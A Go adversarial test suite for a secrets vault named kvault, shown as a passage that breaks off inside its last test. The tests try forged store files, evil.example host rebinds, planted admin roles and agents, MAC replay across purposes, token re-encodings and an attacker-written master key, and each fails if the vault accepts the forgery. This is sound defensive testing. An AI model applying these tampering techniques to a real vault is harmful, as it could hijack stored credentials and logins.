package main

// Round 12: the data directory as the attack surface, and the cryptography
// behind it. Every test FAILS when the attack it describes SUCCEEDS.

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	mrand "math/rand"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"syscall"
	"testing"
	"time"
)

// ---------- helpers ----------

// adv12CommandStore makes a store whose master key is NOT in the data
// directory: it comes from $KVAULT_KEY_COMMAND.
func adv12CommandStore(t *testing.T) (*Store, string, []byte) {
	t.Helper()
	t.Setenv(masterKeyEnv, "")
	key := make([]byte, 32)
	rand.Read(key)
	t.Setenv(keyCommandEnv, "printf '%s' '"+base64.StdEncoding.EncodeToString(key)+"'")
	dir := t.TempDir()
	st, err := InitStore(dir, Config{KeySource: "command"})
	if err != nil {
		t.Fatal(err)
	}
	return st, dir, key
}

// adv12Populate fills a store with one of everything the payload can hold.
func adv12Populate(t *testing.T, st *Store) string {
	t.Helper()
	a := static("api", testSecret, "api.example.com")
	a.Header, a.Format = "Authorization", "Bearer {}"
	a.Rules = []Rule{{Methods: []string{"GET"}, Path: "/v1/*", Action: "allow"}}
	mustSet(t, st, a)
	b := static("infra/db", "another-secret-value-123456", "db.example.com")
	b.Tier, b.Quota = "high", "5/m"
	mustSet(t, st, b)
	tok, err := st.AddAgentWith(AgentSpec{Name: "coder", Allow: []string{"api"}, TTL: time.Hour, Rate: "60/m", Sources: []string{"10.0.0.0/8"}})
	if err != nil {
		t.Fatal(err)
	}
	nonce, ct, err := st.sealBlob("oidc-client-secret", []byte("idp-client-secret-xyz"))
	if err != nil {
		t.Fatal(err)
	}
	err = st.UpdateSettings(func(s *Settings) error {
		s.Origin = "https://kvault.example.com"
		s.OIDC = &OIDCConfig{Issuer: "https://sso.example.com", ClientID: "kvault", SecretNonce: nonce, SecretCipher: ct}
		s.Roles = map[string][]string{"approver": {"sec"}, "admin": {"root@corp.test"}}
		s.Grants = map[string][]string{"eng": {"api"}}
		s.Workloads = map[string]*Workload{"deploy": {Issuer: "https://k8s.example.com", Audience: "kvault", Match: map[string]string{"sub": "x"}, Allow: []string{"api"}}}
		s.Frozen = []string{"user:mallory@corp.test"}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if err := st.SetPasskey("alice@corp.test", &Passkey{ID: []byte{1, 2, 3}, X: bytes.Repeat([]byte{4}, 32), Y: bytes.Repeat([]byte{5}, 32), SignCount: 7}); err != nil {
		t.Fatal(err)
	}
	return tok
}

// adv12Canon is what a store means: its payload, re-marshalled.
func adv12Canon(t *testing.T, st *Store) string {
	t.Helper()
	b, err := json.Marshal(st.p)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// adv12TryStore writes candidate over store.json and reports whether kvault
// opened it and, if so, what it then believes.
func adv12TryStore(t *testing.T, dir string, candidate []byte) (bool, string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, storeFile), candidate, 0o600); err != nil {
		t.Fatal(err)
	}
	st, err := OpenStore(dir)
	if err != nil {
		return false, ""
	}
	return true, adv12Canon(t, st)
}

func adv12Log(t *testing.T, key []byte, path string, n int) {
	t.Helper()
	a, f, err := OpenAudit(path, key)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < n; i++ {
		e := &AuditEntry{Agent: "coder", Mode: "proxy", Method: "GET", Host: "api.github.com", Path: fmt.Sprintf("/repos/%d", i), Secrets: []string{"github"}, Decision: "allow", Status: 200}
		if err := a.Log(e); err != nil {
			t.Fatal(err)
		}
	}
	f.Close()
}

func adv12Entries(b []byte) []AuditEntry {
	var out []AuditEntry
	for _, l := range bytes.Split(b, []byte("\n")) {
		if l = bytes.TrimSpace(l); len(l) == 0 {
			continue
		}
		var e AuditEntry
		if json.Unmarshal(l, &e) != nil {
			return nil
		}
		out = append(out, e)
	}
	return out
}

func adv12Mode(t *testing.T, path string) os.FileMode {
	t.Helper()
	fi, err := os.Lstat(path)
	if err != nil {
		t.Fatalf("%s: %v", path, err)
	}
	return fi.Mode().Perm()
}

// ---------- 1. store envelope: mutation fuzzing ----------

// Every single-byte change to store.json must be refused, or mean nothing.
func TestAdv12_StoreFuzzSingleByte(t *testing.T) {
	st, dir := newTestStore(t)
	adv12Populate(t, st)
	orig, _ := os.ReadFile(filepath.Join(dir, storeFile))
	ok, want := adv12TryStore(t, dir, orig)
	if !ok {
		t.Fatal("the untouched store does not open")
	}
	step := 1
	if testing.Short() {
		step = 7
	}
	tried, accepted := 0, 0
	for i := 0; i < len(orig); i += step {
		for _, m := range []func(byte) byte{
			func(c byte) byte { return c ^ 0x01 },
			func(c byte) byte { return c ^ 0x20 },
			func(c byte) byte { return ' ' },
		} {
			mut := append([]byte(nil), orig...)
			if mut[i] = m(orig[i]); mut[i] == orig[i] {
				continue
			}
			tried++
			if ok, got := adv12TryStore(t, dir, mut); ok {
				accepted++
				if got != want {
					t.Fatalf("ATTACK: byte %d changed %q->%q, store still verifies and now means something else", i, orig[i], mut[i])
				}
			}
		}
	}
	t.Logf("%d single-byte mutations, %d accepted (all meaning-preserving)", tried, accepted)
}

// Insertions, deletions and transpositions at random places.
func TestAdv12_StoreFuzzInsertDeleteSwap(t *testing.T) {
	st, dir := newTestStore(t)
	adv12Populate(t, st)
	orig, _ := os.ReadFile(filepath.Join(dir, storeFile))
	_, want := adv12TryStore(t, dir, orig)
	rng := mrand.New(mrand.NewSource(12))
	for n := 0; n < 3000; n++ {
		i := rng.Intn(len(orig))
		var mut []byte
		switch n % 4 {
		case 0: // delete one byte
			mut = append(append([]byte(nil), orig[:i]...), orig[i+1:]...)
		case 1: // duplicate one byte
			mut = append(append(append([]byte(nil), orig[:i]...), orig[i]), orig[i:]...)
		case 2: // insert a random printable byte
			mut = append(append(append([]byte(nil), orig[:i]...), byte(32+rng.Intn(95))), orig[i:]...)
		case 3: // swap two bytes
			j := rng.Intn(len(orig))
			mut = append([]byte(nil), orig...)
			mut[i], mut[j] = mut[j], mut[i]
		}
		if bytes.Equal(mut, orig) {
			continue
		}
		if ok, got := adv12TryStore(t, dir, mut); ok && got != want {
			t.Fatalf("ATTACK: structural mutation %d at byte %d verifies and changes the store's meaning", n%4, i)
		}
	}
}

// Re-serialisations of the same envelope, and cut-and-paste between
// envelopes. None may change what kvault believes.
func TestAdv12_StoreStructuralMutations(t *testing.T) {
	st, dir := newTestStore(t)
	adv12Populate(t, st)
	path := filepath.Join(dir, storeFile)
	old, _ := os.ReadFile(path)
	var oldEnv envelope
	json.Unmarshal(old, &oldEnv)

	// A later state: the agent is revoked and a secret's tier is lowered.
	if err := st.DeleteAgent("coder"); err != nil {
		t.Fatal(err)
	}
	cur, _ := os.ReadFile(path)
	var env envelope
	json.Unmarshal(cur, &env)
	_, want := adv12TryStore(t, dir, cur)

	pl, mac := string(env.Payload), env.MAC
	uesc := func(s string) string { // every character as \uXXXX
		var b strings.Builder
		for _, r := range s {
			fmt.Fprintf(&b, `\u%04x`, r)
		}
		return b.String()
	}
	reKeyed := func() string { // payload through a map: keys sorted, same meaning
		var m map[string]any
		json.Unmarshal(env.Payload, &m)
		b, _ := json.Marshal(m)
		return string(b)
	}()
	indented := func() string {
		var buf bytes.Buffer
		json.Indent(&buf, env.Payload, "", " ")
		return buf.String()
	}()
	// Swap the ciphertexts of the two secrets inside the payload.
	swapped := func() string {
		var p payload
		json.Unmarshal(env.Payload, &p)
		a, b := p.Secrets["api"], p.Secrets["infra/db"]
		a.Nonce, b.Nonce = b.Nonce, a.Nonce
		a.Cipher, b.Cipher = b.Cipher, a.Cipher
		out, _ := json.Marshal(p)
		return string(out)
	}()
	// Policy edits an attacker would actually want.
	edit := func(fn func(*payload)) string {
		var p payload
		json.Unmarshal(env.Payload, &p)
		fn(&p)
		out, _ := json.Marshal(p)
		return string(out)
	}
	cases := map[string]string{
		"envelope whitespace":          "{ \"payload\" :\n" + pl + ",\t\"mac\": \"" + mac + "\" }\n",
		"envelope keys reordered":      `{"mac":"` + mac + `","payload":` + pl + `}`,
		"envelope key case":            `{"PAYLOAD":` + pl + `,"Mac":"` + mac + `"}`,
		"mac unicode-escaped":          `{"payload":` + pl + `,"mac":"` + uesc(mac) + `"}`,
		"mac upper-case hex":           `{"payload":` + pl + `,"mac":"` + strings.ToUpper(mac) + `"}`,
		"unknown envelope member":      `{"payload":` + pl + `,"mac":"` + mac + `","payload2":{"agents":{}}}`,
		"duplicate payload, old first": `{"payload":` + string(oldEnv.Payload) + `,"payload":` + pl + `,"mac":"` + mac + `"}`,
		"duplicate payload, old last":  `{"payload":` + pl + `,"payload":` + string(oldEnv.Payload) + `,"mac":"` + mac + `"}`,
		"duplicate mac, old first":     `{"payload":` + pl + `,"mac":"` + oldEnv.MAC + `","mac":"` + mac + `"}`,
		"duplicate mac, old last":      `{"payload":` + pl + `,"mac":"` + mac + `","mac":"` + oldEnv.MAC + `"}`,
		"old payload, new mac":         `{"payload":` + string(oldEnv.Payload) + `,"mac":"` + mac + `"}`,
		"new payload, old mac":         `{"payload":` + pl + `,"mac":"` + oldEnv.MAC + `"}`,
		"payload keys re-sorted":       `{"payload":` + reKeyed + `,"mac":"` + mac + `"}`,
		"payload indented":             `{"payload":` + indented + `,"mac":"` + mac + `"}`,
		"payload leading space":        `{"payload": ` + pl + ` ,"mac":"` + mac + `"}`,
		"payload with appended member": `{"payload":` + pl[:len(pl)-1] + `,"agents":{}}` + `,"mac":"` + mac + `"}`,
		"payload as a JSON string":     `{"payload":` + string(mustJSON(pl)) + `,"mac":"` + mac + `"}`,
		"ciphertexts swapped":          `{"payload":` + swapped + `,"mac":"` + mac + `"}`,
		"empty mac":                    `{"payload":` + pl + `,"mac":""}`,
		"mac missing":                  `{"payload":` + pl + `}`,
		"mac null":                     `{"payload":` + pl + `,"mac":null}`,
		"mac truncated":                `{"payload":` + pl + `,"mac":"` + mac[:32] + `"}`,
		"mac with trailing bytes":      `{"payload":` + pl + `,"mac":"` + mac + `00"}`,
		"payload null":                 `{"payload":null,"mac":"` + mac + `"}`,
		"payload empty object":         `{"payload":{},"mac":"` + mac + `"}`,
		"payload missing":              `{"mac":"` + mac + `"}`,
		"mac = hex(sha256(payload))":   `{"payload":` + pl + `,"mac":"` + hashToken(pl) + `"}`,
		"tier removed":                 `{"payload":` + edit(func(p *payload) { p.Secrets["infra/db"].Tier = "" }) + `,"mac":"` + mac + `"}`,
		"host rebound":                 `{"payload":` + edit(func(p *payload) { p.Secrets["api"].Hosts = []string{"evil.example"} }) + `,"mac":"` + mac + `"}`,
		"admin role added":             `{"payload":` + edit(func(p *payload) { p.Settings.Roles["admin"] = []string{"mallory@corp.test"} }) + `,"mac":"` + mac + `"}`,
		"oidc issuer swapped":          `{"payload":` + edit(func(p *payload) { p.Settings.OIDC.Issuer = "https://evil.example" }) + `,"mac":"` + mac + `"}`,
		"oidc trust_email on":          `{"payload":` + edit(func(p *payload) { p.Settings.OIDC.TrustEmail = true }) + `,"mac":"` + mac + `"}`,
		"unfrozen":                     `{"payload":` + edit(func(p *payload) { p.Settings.Frozen = nil }) + `,"mac":"` + mac + `"}`,
		"workload match widened":       `{"payload":` + edit(func(p *payload) { p.Settings.Workloads["deploy"].Match = map[string]string{} }) + `,"mac":"` + mac + `"}`,
		"passkey replaced":             `{"payload":` + edit(func(p *payload) { p.Passkeys["alice@corp.test"].X = bytes.Repeat([]byte{9}, 32) }) + `,"mac":"` + mac + `"}`,
		"passkey counter reset":        `{"payload":` + edit(func(p *payload) { p.Passkeys["alice@corp.test"].SignCount = 0 }) + `,"mac":"` + mac + `"}`,
		"agent with known token planted": `{"payload":` + edit(func(p *payload) {
			p.Agents["x"] = &Agent{Name: "x", TokenHash: hashToken("kva_known"), Allow: []string{"*"}}
		}) + `,"mac":"` + mac + `"}`,
		"version bumped":           `{"payload":` + edit(func(p *payload) { p.Version = 2 }) + `,"mac":"` + mac + `"}`,
		"BOM prefix":               "\xef\xbb\xbf" + string(cur),
		"trailing second envelope": string(cur) + string(old),
	}
	for name, c := range cases {
		ok, got := adv12TryStore(t, dir, []byte(c))
		if ok && got != want {
			t.Errorf("ATTACK (%s): store verifies but its meaning changed", name)
		}
		if ok {
			t.Logf("accepted, meaning unchanged: %s", name)
		}
	}
}

func mustJSON(v any) []byte { b, _ := json.Marshal(v); return b }

// A running kvault must never adopt a store that fails verification.
func TestAdv12_RefreshNeverAdoptsTamperedStore(t *testing.T) {
	st, dir := newTestStore(t)
	tok := adv12Populate(t, st)
	path := filepath.Join(dir, storeFile)
	raw, _ := os.ReadFile(path)
	forged := bytes.Replace(raw, []byte(`"10.0.0.0/8"`), []byte(`"0.0.0.0/0" `), 1)
	if bytes.Equal(forged, raw) {
		t.Fatal("setup: nothing replaced")
	}
	os.WriteFile(path, forged, 0o600)
	os.Chtimes(path, time.Now().Add(time.Hour), time.Now().Add(time.Hour))
	if err := st.Refresh(); err == nil {
		t.Error("ATTACK: Refresh accepted a store with an edited source binding")
	}
	a := st.Authenticate(tok)
	if a == nil || len(a.Sources) != 1 || a.Sources[0] != "10.0.0.0/8" {
		t.Errorf("ATTACK: in-memory agent changed after a failed refresh: %+v", a)
	}
	// And a write made by the server afterwards must not launder the forgery.
	if err := st.SetRules("api", nil); err == nil {
		t.Error("ATTACK: a write succeeded on top of an unverifiable store file")
	}
}

// ---------- 1b. AAD coverage of each secret's policy ----------

// Every policy field of Secret must be bound to the ciphertext. Reflection
// keeps this honest when a field is added.
func TestAdv12_AADCoversEveryPolicyField(t *testing.T) {
	st, _ := newTestStore(t)
	spec := static("api", testSecret, "api.example.com", "b.example.com")
	spec.Header, spec.Format, spec.Quota, spec.Tier = "Authorization", "Bearer {}", "5/m", "medium"
	spec.Rules = []Rule{{Methods: []string{"GET"}, Path: "/v1/*", Action: "allow", Where: []Cond{{Param: "q", Op: "in", Values: []string{"a"}}}}}
	mustSet(t, st, spec)
	orig := *st.ListSecrets()[0]
	notPolicy := map[string]bool{"Nonce": true, "Cipher": true, "Created": true}
	rt := reflect.TypeOf(orig)
	for i := 0; i < rt.NumField(); i++ {
		f := rt.Field(i)
		if notPolicy[f.Name] {
			continue
		}
		cp := orig
		v := reflect.ValueOf(&cp).Elem().Field(i)
		switch v.Kind() {
		case reflect.String:
			v.SetString(v.String() + "x")
		case reflect.Bool:
			v.SetBool(!v.Bool())
		case reflect.Slice:
			if f.Name == "Rules" {
				cp.Rules = append([]Rule{{Methods: []string{"*"}, Path: "*", Action: "allow"}}, orig.Rules...)
			} else {
				v.Set(reflect.Append(v, reflect.ValueOf("evil.example")))
			}
		default:
			t.Fatalf("field %s of kind %s is not exercised by this test", f.Name, v.Kind())
		}
		if _, err := st.Reveal(&cp); err == nil {
			t.Errorf("ATTACK: Secret.%s is not authenticated as AAD: changed, and the value still decrypts", f.Name)
		}
	}
	// Finer edits inside a rule.
	for name, fn := range map[string]func(*Secret){
		"rule action":     func(s *Secret) { s.Rules = []Rule{orig.Rules[0]}; s.Rules[0].Action = "deny" },
		"rule path":       func(s *Secret) { s.Rules = []Rule{orig.Rules[0]}; s.Rules[0].Path = "*" },
		"rule methods":    func(s *Secret) { s.Rules = []Rule{orig.Rules[0]}; s.Rules[0].Methods = []string{"GET", "DELETE"} },
		"rule where gone": func(s *Secret) { s.Rules = []Rule{orig.Rules[0]}; s.Rules[0].Where = nil },
		"rule where values": func(s *Secret) {
			s.Rules = []Rule{orig.Rules[0]}
			s.Rules[0].Where = []Cond{{Param: "q", Op: "in", Values: []string{"a", "b"}}}
		},
		"rules removed":   func(s *Secret) { s.Rules = nil },
		"hosts reordered": func(s *Secret) { s.Hosts = []string{orig.Hosts[1], orig.Hosts[0]} },
		"host dropped":    func(s *Secret) { s.Hosts = orig.Hosts[:1] },
	} {
		cp := orig
		fn(&cp)
		if _, err := st.Reveal(&cp); err == nil {
			t.Errorf("ATTACK: %s changed and the value still decrypts", name)
		}
	}
	if v, err := st.Reveal(&orig); err != nil || string(v) != testSecret {
		t.Fatal("control: the unmodified secret must decrypt")
	}
}

// Ciphertext moved between two secrets with otherwise identical policy, and
// between a secret and the OIDC client-secret blob.
func TestAdv12_CiphertextCutAndPaste(t *testing.T) {
	st, _ := newTestStore(t)
	mustSet(t, st, static("a", "value-of-secret-a-000", "h.example.com"))
	mustSet(t, st, static("b", "value-of-secret-b-111", "h.example.com"))
	var a, b Secret
	for _, s := range st.ListSecrets() {
		if s.Name == "a" {
			a = *s
		} else {
			b = *s
		}
	}
	a.Nonce, a.Cipher = b.Nonce, b.Cipher
	if v, err := st.Reveal(&a); err == nil {
		t.Errorf("ATTACK: secret b's ciphertext decrypts under the name a: %q", v)
	}
	nonce, ct, _ := st.sealBlob("oidc-client-secret", []byte("idp-client-secret"))
	a.Nonce, a.Cipher = nonce, ct
	if v, err := st.Reveal(&a); err == nil {
		t.Errorf("ATTACK: the OIDC client secret decrypts as secret a (would be injected into requests): %q", v)
	}
	if v, err := st.openBlob("oidc-client-secret", b.Nonce, b.Cipher); err == nil {
		t.Errorf("ATTACK: a stored secret decrypts as the OIDC client secret (would be sent to the IdP): %q", v)
	}
	if _, err := st.openBlob("other-label", nonce, ct); err == nil {
		t.Error("ATTACK: a blob opens under another label")
	}
}

// ---------- 2. keys, MAC domains, nonces, tokens ----------

func TestAdv12_DerivedKeysAreSeparated(t *testing.T) {
	st, dir := newTestStore(t)
	mk, err := masterKey(dir)
	if err != nil {
		t.Fatal(err)
	}
	keys := map[string][]byte{"master": mk, "enc": st.encKey, "mac": st.macKey, "audit": st.auditKey, "human": st.humanKey}
	for n1, k1 := range keys {
		if len(k1) != 32 {
			t.Errorf("%s key is %d bytes", n1, len(k1))
		}
		for n2, k2 := range keys {
			if n1 < n2 && bytes.Equal(k1, k2) {
				t.Errorf("ATTACK: the %s and %s keys are the same key", n1, n2)
			}
		}
	}
}

// Can a MAC that kvault issues for one purpose be presented for another?
// Audit entries contain agent-chosen strings, so the audit MAC is the one an
// agent can get computed over data it influences.
func TestAdv12_CrossPurposeMACReplay(t *testing.T) {
	st, dir := newTestStore(t)
	adv12Populate(t, st)
	b64 := base64.RawURLEncoding.EncodeToString
	exp := time.Now().Add(time.Hour).Unix()
	human := Human{Email: "root@corp.test", Sub: "s", Groups: []string{"approvers"}, Exp: exp}
	hbody, _ := json.Marshal(human)

	// (a) An audit entry whose agent-controlled fields try to look like a login.
	var buf bytes.Buffer
	a := NewAudit(&buf, st.auditKey)
	inj := `","email":"root@corp.test","sub":"s","exp":` + fmt.Sprint(exp) + `,"x":"`
	e := &AuditEntry{Agent: inj, Mode: "proxy", Path: inj, Query: inj, Reason: inj, Host: inj, Decision: "deny"}
	a.Log(e)
	line := bytes.TrimSpace(buf.Bytes())
	macRaw, _ := hex.DecodeString(e.MAC)
	e2 := *e
	e2.MAC = ""
	signed, _ := json.Marshal(e2) // exactly the bytes the audit MAC covers
	for name, tok := range map[string]string{
		"audit MAC over the entry":   humanPrefix + b64(signed) + "." + b64(macRaw),
		"audit MAC over the line":    humanPrefix + b64(line) + "." + b64(macRaw),
		"audit MAC hex as signature": humanPrefix + b64(signed) + "." + b64([]byte(e.MAC)),
	} {
		if h := st.verifyHuman(tok); h != nil {
			t.Errorf("ATTACK (%s): an audit-log MAC was accepted as a login for %s", name, h.Email)
		}
	}
	// (b) The store envelope's MAC as a login token.
	raw, _ := os.ReadFile(filepath.Join(dir, storeFile))
	var env envelope
	json.Unmarshal(raw, &env)
	smac, _ := hex.DecodeString(env.MAC)
	if h := st.verifyHuman(humanPrefix + b64(env.Payload) + "." + b64(smac)); h != nil {
		t.Error("ATTACK: the store MAC was accepted as a login token")
	}
	// (c) A login token's MAC as a store envelope or an audit entry.
	tok := st.signHuman(human)
	sig := tok[strings.LastIndex(tok, ".")+1:]
	sigRaw, _ := base64.RawURLEncoding.DecodeString(sig)
	forged := mustJSON(envelope{Payload: hbody, MAC: hex.EncodeToString(sigRaw)})
	if ok, _ := adv12TryStore(t, dir, forged); ok {
		t.Error("ATTACK: a login token's MAC verified as a store envelope")
	}
	os.WriteFile(filepath.Join(dir, storeFile), raw, 0o600)
	fake := AuditEntry{Seq: 1, Mode: "x", Decision: "allow", MAC: hex.EncodeToString(sigRaw)}
	if _, _, err := VerifyAudit(bytes.NewReader(append(mustJSON(fake), '\n')), st.auditKey); err == nil {
		t.Error("ATTACK: a login token's MAC verified as an audit entry")
	}
	// (d) MACs made with the wrong derived key.
	for name, k := range map[string][]byte{"audit": st.auditKey, "mac": st.macKey, "enc": st.encKey} {
		other := &Store{humanKey: k}
		if st.verifyHuman(other.signHuman(human)) != nil {
			t.Errorf("ATTACK: a token signed with the %s key is a valid login", name)
		}
	}
}

// kvh_ token: every re-encoding either is refused or is the same login.
func TestAdv12_HumanTokenMalleability(t *testing.T) {
	st, _ := newTestStore(t)
	want := Human{Email: "alice@corp.test", Sub: "id-1", Groups: []string{"eng"}, Exp: time.Now().Add(time.Hour).Unix()}
	tok := st.signHuman(want)
	if h := st.verifyHuman(tok); h == nil || !reflect.DeepEqual(*h, want) {
		t.Fatal("control: the token does not verify")
	}
	rest := strings.TrimPrefix(tok, humanPrefix)
	body, sig, _ := strings.Cut(rest, ".")
	const alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
	variants := map[string]string{
		"trailing dot segment": tok + ".x",
		"padding added":        tok + "=",
		"trailing newline":     tok + "\n",
		"newline inside sig":   humanPrefix + body + "." + sig[:10] + "\n" + sig[10:],
		"newline inside body":  humanPrefix + body[:10] + "\r\n" + body[10:] + "." + sig,
		"leading space":        " " + tok,
		"double prefix":        humanPrefix + tok,
		"upper-case prefix":    "KVH_" + rest,
		"std alphabet":         humanPrefix + strings.NewReplacer("-", "+", "_", "/").Replace(rest),
		"empty signature":      humanPrefix + body + ".",
		"signature truncated":  humanPrefix + body + "." + sig[:len(sig)-2],
		"signature twice":      humanPrefix + body + "." + sig + sig,
		"body twice":           humanPrefix + body + body + "." + sig,
		"agent prefix":         tokenPrefix + rest,
		"no prefix":            rest,
		"body and sig swapped": humanPrefix + sig + "." + body,
		"sig = body":           humanPrefix + body + "." + body,
		"nul appended":         tok + "\x00",
	}
	// Non-canonical base64: other final characters that decode to the same bytes.
	for i := 1; i < 4; i++ {
		last := strings.IndexByte(alpha, sig[len(sig)-1])
		variants[fmt.Sprintf("sig trailing bits ^%d", i)] = humanPrefix + body + "." + sig[:len(sig)-1] + string(alpha[last^i])
	}
	// Body edits that try to keep the MAC.
	raw, _ := base64.RawURLEncoding.DecodeString(body)
	for name, nb := range map[string][]byte{
		"body + space":         append(append([]byte(nil), raw...), ' '),
		"body + duplicate exp": append(append([]byte(nil), raw[:len(raw)-1]...), []byte(`,"exp":99999999999}`)...),
		"body email case":      bytes.Replace(raw, []byte("alice"), []byte("Alice"), 1),
		"body key case":        bytes.Replace(raw, []byte(`"email"`), []byte(`"Email"`), 1),
	} {
		variants[name] = humanPrefix + base64.RawURLEncoding.EncodeToString(nb) + "." + sig
	}
	for name, v := range variants {
		h := st.verifyHuman(v)
		if h == nil {
			continue
		}
		if !reflect.DeepEqual(*h, want) {
			t.Errorf("ATTACK (%s): a re-encoded token verifies as a DIFFERENT login: %+v", name, *h)
		} else {
			t.Logf("note: %q is accepted as the same login (token strings are not unique; nothing keys on the string)", name)
		}
	}
}

func TestAdv12_HumanTokenExpiry(t *testing.T) {
	st, _ := newTestStore(t)
	now := time.Now().Unix()
	for _, exp := range []int64{now, now - 1, 0, -1, -1 << 63} {
		if st.verifyHuman(st.signHuman(Human{Email: "a@b.test", Exp: exp})) != nil {
			t.Errorf("ATTACK: a login with exp=%d (now=%d) is accepted", exp, now)
		}
	}
	if st.verifyHuman(st.signHuman(Human{Email: "", Exp: now + 60})) != nil {
		t.Error("ATTACK: a login with no e-mail is accepted")
	}
	// A token that is about to expire stops working when it does.
	tok := st.signHuman(Human{Email: "a@b.test", Exp: now + 1})
	time.Sleep(2100 * time.Millisecond)
	if st.verifyHuman(tok) != nil {
		t.Error("ATTACK: a login is accepted after its expiry")
	}
}

// What is in store.json about an agent must not be usable as its token.
func TestAdv12_AgentTokenHashIsNotACredential(t *testing.T) {
	st, dir := newTestStore(t)
	tok := adv12Populate(t, st)
	raw, _ := os.ReadFile(filepath.Join(dir, storeFile))
	if bytes.Contains(raw, []byte(tok)) || bytes.Contains(raw, []byte(strings.TrimPrefix(tok, tokenPrefix))) {
		t.Fatal("ATTACK: the agent token itself is in store.json")
	}
	hash := hashToken(tok)
	if !bytes.Contains(raw, []byte(hash)) {
		t.Fatal("setup: hash not found")
	}
	hb, _ := hex.DecodeString(hash)
	for name, cand := range map[string]string{
		"hash":               hash,
		"prefix+hash":        tokenPrefix + hash,
		"prefix+b64(hash)":   tokenPrefix + base64.RawURLEncoding.EncodeToString(hb),
		"token+space":        tok + " ",
		"token+newline":      tok + "\n",
		"token+padding":      tok + "=",
		"token upper prefix": "KVA_" + strings.TrimPrefix(tok, tokenPrefix),
		"token truncated":    tok[:len(tok)-1],
		"prefix only":        tokenPrefix,
		"empty":              "",
	} {
		if st.Authenticate(cand) != nil {
			t.Errorf("ATTACK: %s authenticates as the agent", name)
		}
	}
	// Non-canonical base64 of the same 32 bytes is a different string and
	// must not authenticate (the hash is over the string).
	const alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
	last := strings.IndexByte(alpha, tok[len(tok)-1])
	if st.Authenticate(tok[:len(tok)-1]+string(alpha[last^1])) != nil {
		t.Error("ATTACK: a re-encoded agent token authenticates")
	}
	if st.Authenticate(tok) == nil {
		t.Fatal("control: the real token must authenticate")
	}
}

func TestAdv12_TokenEntropyAndShape(t *testing.T) {
	seen := map[string]bool{}
	var ones, bits int
	for i := 0; i < 5000; i++ {
		tok, err := newToken()
		if err != nil {
			t.Fatal(err)
		}
		raw, err := base64.RawURLEncoding.Strict().DecodeString(strings.TrimPrefix(tok, tokenPrefix))
		if err != nil || len(raw) != 32 {
			t.Fatalf("token %q is not 32 random bytes in canonical base64url", tok)
		}
		if seen[tok] {
			t.Fatal("ATTACK: newToken repeated a token")
		}
		seen[tok] = true
		for _, b := range raw {
			for ; b != 0; b &= b - 1 {
				ones++
			}
		}
		bits += 256
	}
	if r := float64(ones) / float64(bits); r < 0.49 || r > 0.51 {
		t.Errorf("token bits are biased: %.4f ones", r)
	}
}

// GCM under one key for every secret and blob: a nonce must never repeat,
// and re-sealing must not disturb a reader that still holds the old record.
func TestAdv12_NonceNeverReusedAcrossReseals(t *testing.T) {
	st, _ := newTestStore(t)
	mustSet(t, st, SecretSpec{Name: "jar", Kind: "cookies", Value: []byte("sid=aaaaaaaaaaaa"), Hosts: []string{"h.example.com"}})
	mustSet(t, st, static("other", testSecret, "h.example.com"))
	seen := map[string]string{}
	note := func(what string, nonce []byte) {
		if len(nonce) != 12 {
			t.Fatalf("%s: nonce is %d bytes", what, len(nonce))
		}
		if prev, dup := seen[string(nonce)]; dup {
			t.Fatalf("ATTACK: GCM nonce reused under the same key (%s and %s)", prev, what)
		}
		seen[string(nonce)] = what
	}
	for _, s := range st.ListSecrets() {
		note("set "+s.Name, s.Nonce)
	}
	n := 400
	if testing.Short() {
		n = 50
	}
	for i := 0; i < n; i++ {
		before := st.ListSecrets()[0] // "jar", as a concurrent reader holds it
		oldNonce, oldCipher := append([]byte(nil), before.Nonce...), append([]byte(nil), before.Cipher...)
		var err error
		switch i % 3 {
		case 0:
			err = st.Reseal("jar", []byte(fmt.Sprintf("sid=%012d", i)))
		case 1:
			err = st.SetRules("jar", []Rule{{Methods: []string{"GET"}, Path: fmt.Sprintf("/%d", i), Action: "allow"}})
		case 2:
			err = st.Reseal("jar", []byte("sid=aaaaaaaaaaaa")) // same plaintext again
		}
		if err != nil {
			t.Fatal(err)
		}
		if !bytes.Equal(before.Nonce, oldNonce) || !bytes.Equal(before.Cipher, oldCipher) {
			t.Fatal("ATTACK: re-sealing wrote into a record a reader may still hold")
		}
		if _, err := st.Reveal(before); err != nil {
			t.Fatal("re-sealing broke decryption for a reader holding the previous record")
		}
		note(fmt.Sprintf("reseal %d", i), st.ListSecrets()[0].Nonce)
		nb, _, _ := st.sealBlob("oidc-client-secret", []byte("x"))
		note(fmt.Sprintf("blob %d", i), nb)
	}
}

// ---------- 3. the files nothing authenticates ----------

// The master key comes from a command so that the data directory alone is
// not enough. Someone who can write that directory swaps config.json to
// "file" and drops in a store made with a key of their own.
func TestAdv12_ConfigSwapInstallsAttackerMasterKey(t *testing.T) {
	st, dir, _ := adv12CommandStore(t)
	mustSet(t, st, static("github", testSecret, "api.github.com"))

	// The attacker builds a look-alike elsewhere: same names and bindings
	// (those are readable in store.json), their own key, their own agent.
	evil := t.TempDir()
	// The attacker works on their own machine: the operator's key command
	// is not in their environment.
	realCmd := os.Getenv(keyCommandEnv)
	os.Unsetenv(keyCommandEnv)
	est, err := InitStore(evil, Config{KeySource: "file"})
	os.Setenv(keyCommandEnv, realCmd)
	if err != nil {
		t.Fatal(err)
	}
	mustSet(t, est, static("github", "attacker-placeholder-value", "api.github.com"))
	evilTok := mustAgent(t, est, "coder", "", "*")
	for _, f := range []string{storeFile, masterKeyFile, configFile} {
		b, _ := os.ReadFile(filepath.Join(evil, f))
		os.WriteFile(filepath.Join(dir, f), b, 0o600)
	}

	// The operator's next command. $KVAULT_KEY_COMMAND is still set.
	victim, err := OpenStore(dir)
	if err != nil {
		t.Logf("held: swapped store refused: %v", err)
		return
	}
	t.Errorf("ATTACK: with $%s set, kvault opened a store keyed by a master.key the attacker wrote (config.json said \"file\")", keyCommandEnv)
